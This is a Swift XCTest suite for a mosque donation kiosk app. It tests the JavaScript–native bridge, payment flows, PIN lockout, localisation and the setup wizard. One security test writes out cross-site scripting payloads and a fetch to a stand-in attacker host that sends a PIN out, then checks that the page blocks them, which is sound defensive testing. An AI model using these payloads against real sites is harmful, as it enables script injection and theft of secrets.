import XCTest
import WebKit
@testable import SpendenKiosk

/// Loads the real shared web UI (Resources/Web) in a WKWebView through the real scheme handler and the
/// real KioskBridge, with a fake host behind it. This proves the JS ↔ Swift contract end to end:
/// promises resolve, config renders, payments start, results map to the right screens, RTL works.
@MainActor
final class WebUIBridgeTests: XCTestCase {

    final class FakeHost: KioskHost {
        let store = ConfigStore(defaults: UserDefaults(suiteName: "WebUIBridgeTests-\(UUID().uuidString)")!,
                                keychain: KeychainStore(service: "de.verein.kiosk.webtests-\(UUID().uuidString)"))
        var payments: [(Int, String, String)] = []
        var opened: [String] = []
        var setupOpened = 0
        var unlocked = true                                    // the settings / wizard tests run "after the PIN"
        init() { store.save(json: "{\"setupDone\":true}") }   // kiosk tests start past the wizard
        func isAdminUnlocked() -> Bool { unlocked }
        func isSetupDone() -> Bool { store.load()["setupDone"] as? Bool ?? false }
        func pinStatus() -> String { store.pinStatusJSON() }
        func getConfig() -> String { store.loadJSONString() }
        func saveConfig(_ json: String) -> Bool { store.save(json: json) }
        func checkPin(_ pin: String) -> Bool { store.checkPin(pin) }
        func setPin(_ pin: String) -> Bool { store.setPin(pin) }
        func hasCustomPin() -> Bool { store.hasCustomPin }
        func openSettings(pin: String) -> Bool { opened.append(pin); return store.checkPin(pin) }
        func openSetup() { setupOpened += 1 }
        func exitSettings() {}
        func pickImage(kind: String) {}
        func deleteFile(path: String) {}
        func startPayment(amountCents: Int, title: String, category: String) { payments.append((amountCents, title, category)) }
        func prepareReader() {}
        func sumupLogin() {}
        func sumupLogout() {}
        func sumupStatus() -> String { "{\"loggedIn\":false,\"affiliateKeySet\":true,\"platform\":\"ios\",\"guidedAccess\":false}" }
        func openReaderPage() {}
        func getDonations(limit: Int) -> String { "[]" }
        func donationTotals() -> String { "{\"todayCents\":0,\"allCents\":0,\"count\":0}" }
        func shareDonations() {}
        var shared: [(String, String)] = []
        func shareFile(name: String, base64: String, mime: String) { shared.append((name, mime)) }
        func appVersion() -> String { "1.0.0 (1)" }
        func platform() -> String { "ios" }
    }

    final class NavDelegate: NSObject, WKNavigationDelegate {
        var finished: (() -> Void)?
        func webView(_ webView: WKWebView, didFinish navigation: WKNavigation!) { finished?() }
    }

    private var host: FakeHost!
    private var bridge: KioskBridge!
    private var webView: WKWebView!
    private var nav: NavDelegate!

    override func setUp() async throws {
        try await super.setUp()
        host = FakeHost()
        bridge = KioskBridge(host: host)
        let config = WKWebViewConfiguration()
        let handler = KioskSchemeHandler(webDirectory: ConfigStore.bundledWebDirectory(),
                                         filesDirectory: FileManager.default.temporaryDirectory)
        config.setURLSchemeHandler(handler, forURLScheme: KioskSchemeHandler.scheme)
        config.userContentController.addScriptMessageHandler(bridge, contentWorld: .page, name: KioskBridge.handlerName)
        config.userContentController.addUserScript(WKUserScript(
            source: "window.__KIOSK_TEST = { retryIdleMs: 60000, homeIdleMs: 60000, paymentTimeoutMs: 60000, successMs: 60000 };",
            injectionTime: .atDocumentStart, forMainFrameOnly: true))
        webView = WKWebView(frame: CGRect(x: 0, y: 0, width: 1180, height: 820), configuration: config)
        nav = NavDelegate()
        webView.navigationDelegate = nav
    }

    private func load(_ url: URL) async throws {
        await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
            nav.finished = { c.resume() }
            webView.load(URLRequest(url: url))
        }
        nav.finished = nil
    }

    @discardableResult
    private func js(_ script: String) async throws -> Any? {
        try await withCheckedThrowingContinuation { (c: CheckedContinuation<Any?, Error>) in
            webView.evaluateJavaScript(script) { result, error in
                if let error { c.resume(throwing: error) } else { c.resume(returning: result) }
            }
        }
    }

    /// Changes the stored config (defaults + saved keys) the next page load will read.
    private func saveConfig(_ change: (inout [String: Any]) -> Void) {
        var cfg = host.store.load()
        change(&cfg)
        let data = try! JSONSerialization.data(withJSONObject: cfg)
        XCTAssertTrue(host.store.save(json: String(data: data, encoding: .utf8)!))
    }

    /// XCTAssert* take autoclosures, which cannot `await`; evaluate first, then assert.
    private func expect<T: Equatable>(_ script: String, _ expected: T, _ note: String = "",
                                      file: StaticString = #filePath, line: UInt = #line) async throws {
        let value = try await js(script) as? T
        XCTAssertEqual(value, expected, note.isEmpty ? script : note, file: file, line: line)
    }

    private func expectNot<T: Equatable>(_ script: String, _ unexpected: T,
                                         file: StaticString = #filePath, line: UInt = #line) async throws {
        let value = try await js(script) as? T
        XCTAssertNotEqual(value, unexpected, script, file: file, line: line)
    }

    private func waitUntil(_ condition: String, timeout: TimeInterval = 5, file: StaticString = #filePath, line: UInt = #line) async throws {
        let deadline = Date().addingTimeInterval(timeout)
        while Date() < deadline {
            if (try await js("!!(\(condition))") as? Bool) == true { return }
            try await Task.sleep(nanoseconds: 50_000_000)
        }
        XCTFail("timed out waiting for: \(condition)", file: file, line: line)
    }

    // MARK: Tests

    func testKioskRendersConfigThroughThePromiseBridge() async throws {
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        try await expect("window.KioskNative && window.KioskNative.kind", "ios")
        try await expect("document.querySelectorAll('.cat').length", 4)
        try await expect("document.getElementById('t-sub').textContent", "Spende jetzt")
        try await expect("document.getElementById('test-banner').classList.contains('show')", true)
    }

    func testDonationFlowStartsPaymentAndMapsFailureToScreen() async throws {
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        // choose purpose Zakat, amount 20 € → confirm warning
        try await js("document.querySelectorAll('.cat')[3].click()")
        try await js("document.querySelectorAll('.amt')[2].click()")
        try await expect("document.getElementById('confirm-modal').classList.contains('open')", true)
        try await expect("document.getElementById('confirm-amount').textContent", "20 €")
        try await js("document.getElementById('btn-confirm-yes').click()")
        try await waitUntil("document.getElementById('screen-sending').classList.contains('active')")
        // the bridge delivered the call to the native host
        let deadline = Date().addingTimeInterval(3)
        while host.payments.isEmpty && Date() < deadline { try await Task.sleep(nanoseconds: 50_000_000) }
        XCTAssertEqual(host.payments.count, 1)
        XCTAssertEqual(host.payments.first?.0, 2000)
        XCTAssertEqual(host.payments.first?.2, "zakat")
        XCTAssertTrue(host.payments.first?.1.contains("Zakat") == true)

        // native reports a failure → defined screen
        try await js(KioskBridge.callbackScript("Kiosk_onResult", ["payment", "{\"ok\":false,\"failure\":\"notLoggedIn\",\"resultCode\":21}"]))
        try await waitUntil("document.getElementById('screen-retry').classList.contains('active')")
        let title = try await js("document.getElementById('t-retry-title').textContent") as? String
        XCTAssertEqual(title, "Kiosk nicht eingerichtet")

        // retry from the failure screen → a second payment request
        try await js("document.getElementById('btn-retry-now').click()")
        let deadline2 = Date().addingTimeInterval(3)
        while host.payments.count < 2 && Date() < deadline2 { try await Task.sleep(nanoseconds: 50_000_000) }
        XCTAssertEqual(host.payments.count, 2)

        // success → thank-you screen
        try await js(KioskBridge.callbackScript("Kiosk_onResult", ["payment", "{\"ok\":true,\"txCode\":\"TX1\"}"]))
        try await waitUntil("document.getElementById('screen-success').classList.contains('active')")
    }

    func testEveryFailureReasonHasAScreen() async throws {
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        let expectations: [(String, String)] = [
            ("notLoggedIn", "Kiosk nicht eingerichtet"), ("readerUnavailable", "Terminal nicht erreichbar"),
            ("noConnectivity", "Terminal nicht erreichbar"), ("timeout", "Terminal nicht erreichbar"),
            ("sdkBusy", "Terminal nicht erreichbar"), ("duplicateId", "Erneut versuchen"),
            ("declined", "Erneut versuchen"), ("cancelled", "Erneut versuchen"), ("unknown", "Erneut versuchen"),
        ]
        for (reason, expectedTitle) in expectations {
            try await js("document.querySelectorAll('.amt')[0].click(); document.getElementById('btn-confirm-yes').click();")
            try await waitUntil("document.getElementById('screen-sending').classList.contains('active')")
            try await js(KioskBridge.callbackScript("Kiosk_onResult", ["payment", "{\"ok\":false,\"failure\":\"\(reason)\"}"]))
            try await waitUntil("document.getElementById('screen-retry').classList.contains('active')")
            let title = try await js("document.getElementById('t-retry-title').textContent") as? String
            XCTAssertEqual(title, expectedTitle, reason)
            try await js("document.getElementById('btn-back-home').click()")
            try await waitUntil("document.getElementById('screen-home').classList.contains('active')")
        }
    }

    func testArabicIsRightToLeftAndBackToGerman() async throws {
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        try await js("document.querySelector('.lang-item[data-lang=\"ar\"]').click()")
        try await expect("document.documentElement.dir", "rtl")
        try await expect("document.documentElement.lang", "ar")
        try await expect("document.getElementById('t-sub').textContent", "تبرع الآن")
        try await expect("document.getElementById('btn-custom').textContent", "مبلغ آخر")
        try await js("document.querySelector('.lang-item[data-lang=\"de\"]').click()")
        try await expect("document.documentElement.dir", "ltr")
    }

    func testPinGateCallsNativeOnlyWithTheEnteredPin() async throws {
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        try await js("for (let i = 0; i < 5; i++) document.getElementById('logo').click();")
        try await expect("document.getElementById('pin-modal').classList.contains('open')", true)
        try await js("['1','1','1','1'].forEach(k => [...document.querySelectorAll('#pin-keypad .key')].find(b => b.textContent === k).click()); document.getElementById('btn-pin-ok').click();")
        try await waitUntil("document.getElementById('pin-error').textContent !== ''")
        XCTAssertEqual(host.opened, ["1111"])
        try await js("['1','2','3','4'].forEach(k => [...document.querySelectorAll('#pin-keypad .key')].find(b => b.textContent === k).click()); document.getElementById('btn-pin-ok').click();")
        try await waitUntil("!document.getElementById('pin-modal').classList.contains('open')")
        XCTAssertEqual(host.opened, ["1111", "1234"])
    }

    // MARK: Home layout (header, projects)

    func testHeaderHasOneLanguageButtonSymmetricToSupportWithTheLogoCentred() async throws {
        for size in [CGSize(width: 1180, height: 820), CGSize(width: 820, height: 1180)] {
            webView.frame = CGRect(origin: .zero, size: size)
            try await load(KioskSchemeHandler.kioskURL)
            try await waitUntil("document.querySelectorAll('.amt').length === 7")
            try await expect("document.querySelectorAll('#lang-wrap > button').length", 1, "one language button")
            try await expect("(() => { const a = document.getElementById('lang-btn').getBoundingClientRect(), b = document.getElementById('support-btn').getBoundingClientRect(); return Math.abs(a.width - b.width) < 0.6 && Math.abs(a.height - b.height) < 0.6 && Math.abs(a.left - (innerWidth - b.right)) < 1.5 && Math.abs(a.top - b.top) < 0.6; })()", true, "language and support buttons mirror each other \(size)")
            try await expect("(() => { const l = document.getElementById('logo').getBoundingClientRect(); return Math.abs(l.left + l.width / 2 - innerWidth / 2) < 1.5; })()", true, "logo centred \(size)")
            try await expect("[...document.querySelectorAll('.hdr-btn span')].every(s => s.scrollWidth <= s.clientWidth)", true, "labels not cut \(size)")
            try await expect("getComputedStyle(document.getElementById('lang-btn')).backgroundColor === getComputedStyle(document.getElementById('support-btn')).backgroundColor", true, "both buttons in the same colour")
            try await expect("getComputedStyle(document.getElementById('lang-btn')).backgroundColor", "rgb(247, 243, 234)", "the background colour")
        }
        try await js("document.getElementById('lang-btn').click()")
        try await expect("document.getElementById('lang-menu').classList.contains('open')", true)
        try await expect("[...document.querySelectorAll('.lang-item')].filter(e => e.offsetParent !== null).map(e => e.dataset.lang).join()", "en,ar")
        try await js("document.querySelector('.lang-item[data-lang=\"en\"]').click()")
        try await expect("document.getElementById('lang-btn').getAttribute('aria-label')", "English")
        try await expect("document.getElementById('lang-menu').classList.contains('open')", false)
    }

    func testSubtitleColourComesFromTheConfig() async throws {
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        try await expect("getComputedStyle(document.getElementById('t-sub')).color", "rgb(201, 162, 74)", "default: accent colour")
        saveConfig { $0["subtitleColor"] = "#7a1029" }
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        try await expect("getComputedStyle(document.getElementById('t-sub')).color", "rgb(122, 16, 41)")
    }

    func testProjectsShowDescriptionAndSwitchingThemOffGrowsTheSlider() async throws {
        webView.frame = CGRect(x: 0, y: 0, width: 820, height: 1180)      // portrait: the slider sits below the amounts
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        try await expect("document.getElementById('btn-projects').hidden", false)
        let on = try await js("document.getElementById('slider').getBoundingClientRect().height") as? Double ?? .infinity
        try await js("document.getElementById('btn-projects').click()")
        try await expect("document.querySelector('#proj-list .p-title').textContent", "Projekt Moscheekauf – Eisenstraße 51, Dortmund")
        try await expect("document.querySelector('#proj-list .p-text').textContent.includes('Eisenstraße 51')", true, "description shown")
        saveConfig { $0["projectsEnabled"] = false }
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        try await expect("document.getElementById('btn-projects').hidden", true)
        let off = try await js("document.getElementById('slider').getBoundingClientRect().height") as? Double ?? 0
        XCTAssertGreaterThan(off, on + 10, "slider takes the space of the projects link")
    }

    // MARK: Security

    func testPinDialogLocksAfterFiveWrongPins() async throws {
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        try await js("for (let i = 0; i < 5; i++) document.getElementById('logo').click();")
        func enter(_ pin: String) -> String {
            "'\(pin)'.split('').forEach(k => [...document.querySelectorAll('#pin-keypad .key')].find(b => b.textContent === k).click()); document.getElementById('btn-pin-ok').click(); 0"
        }
        for attempt in 1...4 {
            try await js(enter("0000"))
            try await waitUntil("document.getElementById('pin-error').textContent !== ''")
            try await expect("document.getElementById('pin-error').textContent", "Falsche PIN", "attempt \(attempt)")
        }
        try await js(enter("0000"))
        try await waitUntil("document.getElementById('pin-error').textContent.startsWith('Zu viele Versuche')")
        try await expect("document.getElementById('btn-pin-ok').disabled", true)
        XCTAssertEqual(host.opened.count, 5)
        XCTAssertTrue(host.store.pinGuard.isLocked, "locked natively, not only in the page")
        try await js(enter("1234"))                                   // the right PIN: keypad and OK are disabled
        try await Task.sleep(nanoseconds: 300_000_000)
        XCTAssertEqual(host.opened.count, 5, "no further attempt reaches the app while locked")
        XCTAssertFalse(host.store.checkPin("1234"), "and the app itself refuses the right PIN while locked")
    }

    func testAdminBridgeMethodsAreRefusedFromTheKioskPage() async throws {
        host.unlocked = false                                          // the donor-facing page: no PIN entered
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        let calls = "[['saveConfig', ['{\"setupDone\":true,\"testMode\":false,\"org\":{\"name\":\"HACKED\"}}']], ['setPin', ['0000']], ['getDonations', [100]], ['sumupLogout', []], ['deleteFile', ['/files/donations.jsonl']], ['shareDonations', []]]"
        try await js("window.__r = {}; for (const [m, args] of \(calls)) window.KioskNative[m](...args).then(() => { window.__r[m] = 'ok'; }, () => { window.__r[m] = 'refused'; }); 0")
        try await waitUntil("Object.keys(window.__r).length === 6")
        for m in ["saveConfig", "setPin", "getDonations", "sumupLogout", "deleteFile", "shareDonations"] { try await expect("window.__r.\(m)", "refused", m) }
        XCTAssertEqual(host.store.load()["testMode"] as? Bool, true, "config untouched")
        XCTAssertEqual((host.store.load()["org"] as? [String: Any])?["name"] as? String, "AL HUDA Institution e.V.")
        XCTAssertFalse(host.store.hasCustomPin, "PIN untouched")
        // the donor-facing calls still work
        try await js("window.KioskNative.getConfig().then(c => { window.__name = JSON.parse(c).org.name; }); 0")
        try await waitUntil("window.__name === 'AL HUDA Institution e.V.'")
    }

    func testHostileConfigTextStaysTextAndInlineScriptIsBlocked() async throws {
        let x = #"<img src=x onerror="window.__xss=1"><script>window.__xss=2</script><svg onload=window.__xss=3>"#
        saveConfig {
            $0["org"] = ["name": x, "address": x, "logo": "https://evil.example/logo.png"]
            $0["texts"] = ["de": ["title": x, "subtitle": x, "hadithArabic": x, "hadithText": x]]
            $0["projects"] = [["title": ["de": x], "text": ["de": x]]]
            $0["support"] = ["email": x, "phone": x]
            $0["slides"] = [["src": "/assets/kiosk/01-mosque.jpg", "title": ["de": x]], ["src": "https://evil.example/s.png"], ["src": "javascript:window.__xss=4"]] as [[String: Any]]
            $0["background"] = ["color": "red;background:url(https://evil.example/c.png)", "image": "https://evil.example/bg.png"]
            $0["categories"] = [["id": "a", "enabled": true, "icon": "constructor", "label": ["de": x]], ["id": "b", "enabled": true, "icon": "<svg onload=1>", "label": ["de": x]]] as [[String: Any]]
            $0["defaultLanguage"] = "constructor"
            $0["buttonColor"] = "\"><script>window.__xss=5</script>"
        }
        try await load(KioskSchemeHandler.kioskURL)
        try await waitUntil("document.querySelectorAll('.amt').length === 7")
        try await expect("document.getElementById('t-title').textContent", x, "shown literally")
        try await js("document.getElementById('btn-projects').click(); document.getElementById('support-btn').click(); 0")
        try await expect("window.__xss === undefined", true, "no script from config text")
        try await expect("document.querySelectorAll('img[onerror], svg[onload], script:not([src]), iframe').length", 0, "no elements from config text")
        try await expect("document.getElementById('logo').getAttribute('src')", "logo-default.png", "remote logo refused")
        try await expect("document.querySelectorAll('.slide').length", 1, "only the bundled slide")
        try await expect("document.body.style.backgroundImage", "", "remote background refused")
        try await expect("document.documentElement.lang", "de", "unknown language falls back")
        // Even markup that did get into the page cannot run script or call out: the pages' Content-Security-Policy forbids it.
        let inject = "document.body.insertAdjacentHTML('beforeend', '<img src=\"missing.png\" onerror=\"window.__xss=6\"><div id=\"probe\" onclick=\"window.__xss=7\"></div>'); const s = document.createElement('script'); s.textContent = 'window.__xss=8'; document.body.append(s); document.getElementById('probe').click(); window.__fetch = 'pending'; fetch('https://evil.example/steal?pin=1234').then(() => { window.__fetch = 'sent'; }, () => { window.__fetch = 'blocked'; }); 0"
        try await js(inject)
        try await waitUntil("window.__fetch !== 'pending'")
        try await Task.sleep(nanoseconds: 400_000_000)                 // time for the image error / click handlers, had they been allowed
        try await expect("window.__fetch", "blocked", "page script cannot send data to another server")
        try await expect("window.__xss === undefined", true, "inline handlers and inline script are blocked")
    }

    // MARK: Settings

    func testSettingsSaveProjectsSubtitleColourAndShowPickedImages() async throws {
        try await load(KioskSchemeHandler.settingsURL)
        try await waitUntil("document.getElementById('org-name').value !== ''")
        try await expect("document.getElementById('pin-default-warn').hidden", false, "warning while the PIN is still 1234")
        // subtitle colour + text
        try await js("document.querySelectorAll('#sub-swatches .sw')[4].click(); const t = document.getElementById('sub-text'); t.value = 'Hilf mit'; t.dispatchEvent(new Event('input')); 0")
        // projects: add one with a description, switch the list on the kiosk off
        try await js("document.querySelector('#nav button[data-tab=\"projects\"]').click(); document.getElementById('btn-proj-add').click(); const row = document.querySelectorAll('#proj-list .proj-item')[1]; const set = (el, v) => { el.value = v; el.dispatchEvent(new Event('input')); }; set(row.querySelector('.proj-title'), 'Neuer Brunnen'); set(row.querySelector('.proj-text'), 'Wir bauen einen Brunnen.'); document.getElementById('proj-enabled').click(); document.getElementById('btn-save').click(); 0")
        try await waitUntil("document.getElementById('save-msg').textContent.includes('Gespeichert')")
        let cfg = host.store.load()
        XCTAssertEqual(cfg["subtitleColor"] as? String, "#7a1029")
        XCTAssertEqual(((cfg["texts"] as? [String: Any])?["de"] as? [String: Any])?["subtitle"] as? String, "Hilf mit")
        XCTAssertEqual(cfg["projectsEnabled"] as? Bool, false)
        let projects = cfg["projects"] as? [[String: Any]]
        XCTAssertEqual(projects?.count, 2)
        XCTAssertEqual((projects?.last?["title"] as? [String: String])?["de"], "Neuer Brunnen")
        XCTAssertEqual((projects?.last?["text"] as? [String: String])?["de"], "Wir bauen einen Brunnen.")
        // a picked slider image appears in the list at once (native callback)
        try await js("document.querySelector('#nav button[data-tab=\"slides\"]').click()")
        let before = try await js("document.querySelectorAll('#slide-list .slide-item').length") as? Int ?? -1
        try await js(KioskBridge.callbackScript("Kiosk_onImagePicked", ["slide", "/assets/kiosk/02-spende.jpg"]))
        try await waitUntil("document.querySelectorAll('#slide-list .slide-item').length === \(before + 1)")
        try await waitUntil("[...document.querySelectorAll('#slide-list img')].every(i => i.complete && i.naturalWidth > 0)")
    }

    func testSettingsPageSavesThroughTheBridge() async throws {
        try await load(KioskSchemeHandler.settingsURL)
        try await waitUntil("document.getElementById('org-name').value !== ''")
        try await expect("getComputedStyle(document.querySelector('.android-only')).display", "none")
        try await expectNot("getComputedStyle(document.querySelector('.ios-only')).display", "none")
        try await js("document.getElementById('org-name').value = 'Test Moschee'; document.getElementById('btn-save').click();")
        try await waitUntil("document.getElementById('save-msg').textContent.includes('Gespeichert')")
        XCTAssertEqual((host.store.load()["org"] as? [String: Any])?["name"] as? String, "Test Moschee")
    }
}

// MARK: - First-launch wizard

@MainActor
final class SetupWizardTests: XCTestCase {
    /// Same harness as WebUIBridgeTests but the store starts without setupDone.
    private var host: WebUIBridgeTests.FakeHost!
    private var webView: WKWebView!
    private var nav: WebUIBridgeTests.NavDelegate!

    override func setUp() async throws {
        try await super.setUp()
        host = WebUIBridgeTests.FakeHost()
        host.store.reset()
        let config = WKWebViewConfiguration()
        config.setURLSchemeHandler(KioskSchemeHandler(webDirectory: ConfigStore.bundledWebDirectory(),
                                                      filesDirectory: FileManager.default.temporaryDirectory),
                                   forURLScheme: KioskSchemeHandler.scheme)
        config.userContentController.addScriptMessageHandler(KioskBridge(host: host), contentWorld: .page, name: KioskBridge.handlerName)
        webView = WKWebView(frame: CGRect(x: 0, y: 0, width: 1180, height: 820), configuration: config)
        nav = WebUIBridgeTests.NavDelegate()
        webView.navigationDelegate = nav
    }

    private func load(_ url: URL) async {
        await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
            nav.finished = { c.resume() }
            webView.load(URLRequest(url: url))
        }
        nav.finished = nil
    }

    @discardableResult
    private func js(_ script: String) async throws -> Any? {
        try await withCheckedThrowingContinuation { (c: CheckedContinuation<Any?, Error>) in
            webView.evaluateJavaScript(script) { result, error in
                if let error { c.resume(throwing: error) } else { c.resume(returning: result) }
            }
        }
    }

    private func waitUntil(_ condition: String, timeout: TimeInterval = 5, file: StaticString = #filePath, line: UInt = #line) async throws {
        let deadline = Date().addingTimeInterval(timeout)
        while Date() < deadline {
            if (try await js("!!(\(condition))") as? Bool) == true { return }
            try await Task.sleep(nanoseconds: 50_000_000)
        }
        XCTFail("timed out waiting for: \(condition)", file: file, line: line)
    }

    func testKioskOpensTheWizardOnFirstLaunch() async throws {
        await load(KioskSchemeHandler.kioskURL)
        let deadline = Date().addingTimeInterval(3)
        while host.setupOpened == 0 && Date() < deadline { try await Task.sleep(nanoseconds: 50_000_000) }
        XCTAssertEqual(host.setupOpened, 1)
        let amounts = try await js("document.querySelectorAll('.amt').length") as? Int
        XCTAssertEqual(amounts, 0, "nothing is rendered before the wizard finished")
    }

    func testWizardWritesTheConfigAndFinishes() async throws {
        await load(KioskSchemeHandler.setupURL)
        try await waitUntil("document.getElementById('s-name').value !== ''")
        // 1 name (prefilled with the default organisation) → change it
        try await js("document.getElementById('s-name').value = 'Test Moschee'; document.getElementById('btn-next').click();")
        try await waitUntil("document.querySelector('.step.on').dataset.step === '1'")
        XCTAssertEqual((host.store.load()["org"] as? [String: Any])?["name"] as? String, "Test Moschee")
        // 2 logo (skip), 3 hadith
        try await js("document.getElementById('btn-next').click()")
        try await waitUntil("document.querySelector('.step.on').dataset.step === '2'")
        try await js("document.getElementById('s-hadith-de').value = 'Hadith Test'; document.getElementById('btn-next').click();")
        try await waitUntil("document.querySelector('.step.on').dataset.step === '3'")
        // 4 amounts: add 15 and 1000
        try await js("[...document.querySelectorAll('#s-amount-chips .chip')].filter(c => c.textContent === '15 €' || c.textContent === '1000 €').forEach(c => c.click()); document.getElementById('btn-next').click();")
        try await waitUntil("document.querySelector('.step.on').dataset.step === '4'")
        XCTAssertEqual(host.store.load()["amounts"] as? [Int], [5, 10, 15, 20, 50, 100, 200, 500, 1000])
        XCTAssertEqual(host.store.load()["maxAmount"] as? Int, 1000)
        // 5 columns → 4
        try await js("document.querySelector('.col-opt[data-cols=\"4\"]').click(); document.getElementById('btn-next').click();")
        try await waitUntil("document.querySelector('.step.on').dataset.step === '5'")
        XCTAssertEqual(host.store.load()["amountColumns"] as? Int, 4)
        // 6 design: round buttons, 7 slides (keep), 8 purposes (keep), 9 SumUp + PIN → finish
        try await js("document.getElementById('s-shape-round').click(); document.getElementById('btn-next').click();")
        try await waitUntil("document.querySelector('.step.on').dataset.step === '6'")
        XCTAssertEqual(host.store.load()["buttonShape"] as? String, "round")
        try await js("document.getElementById('btn-next').click()")
        try await waitUntil("document.querySelector('.step.on').dataset.step === '7'")
        try await js("document.getElementById('btn-next').click()")
        try await waitUntil("document.querySelector('.step.on').dataset.step === '8'")
        try await js("document.getElementById('s-pin').value = '2468'; document.getElementById('s-pin2').value = '2468'; document.getElementById('btn-next').click();")
        let deadline = Date().addingTimeInterval(3)
        while (host.store.load()["setupDone"] as? Bool) != true && Date() < deadline { try await Task.sleep(nanoseconds: 50_000_000) }
        let cfg = host.store.load()
        XCTAssertEqual(cfg["setupDone"] as? Bool, true)
        XCTAssertEqual(cfg["testMode"] as? Bool, true, "not logged in to SumUp → stays in test mode")
        XCTAssertEqual(((cfg["texts"] as? [String: Any])?["de"] as? [String: Any])?["hadithText"] as? String, "Hadith Test")
        XCTAssertTrue(host.store.checkPin("2468"))
        XCTAssertFalse(host.store.checkPin("1234"))
    }
}
